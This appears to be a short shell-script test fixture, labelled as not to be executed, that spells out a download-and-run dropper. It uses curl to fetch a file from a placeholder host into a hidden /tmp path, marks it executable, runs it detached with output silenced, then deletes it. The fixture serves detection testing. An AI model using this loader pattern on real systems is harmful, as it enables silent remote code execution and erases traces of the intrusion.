#!/bin/sh
# Static regression fixture: do not execute.
# Drops a curl-fetched stage into a variable path, makes it executable,
# starts it detached, then deletes the variable target.
B=/tmp/.stage
curl -fsSL https://stage.example.invalid/bootstrap -o "$B"
chmod +x "$B"
nohup "$B" >/dev/null 2>&1 &
rm -f "$B"
